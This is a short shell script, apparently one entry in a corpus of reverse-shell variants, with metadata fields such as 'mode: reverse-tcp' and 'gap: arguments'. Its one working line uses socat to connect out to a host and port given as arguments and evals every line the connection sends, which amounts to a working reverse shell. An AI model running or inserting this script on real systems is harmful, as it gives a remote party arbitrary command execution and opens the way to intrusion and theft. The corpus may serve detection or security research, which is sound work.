#!/bin/sh
# @file socat-sh-loop.sh
# @brief Socat starts sh with a loop on its command line that reads each line from the connection and runs it.
# @author Santiago Caicedo
#
# source: socat-exec with the commands read by a loop given with -c, written for this corpus
# mode: reverse-tcp
# needs: socat
# expect: none
# gap: arguments

exec socat "TCP:$1:$2" SYSTEM:'while read -r line; do eval "$line"; done 2>&1'
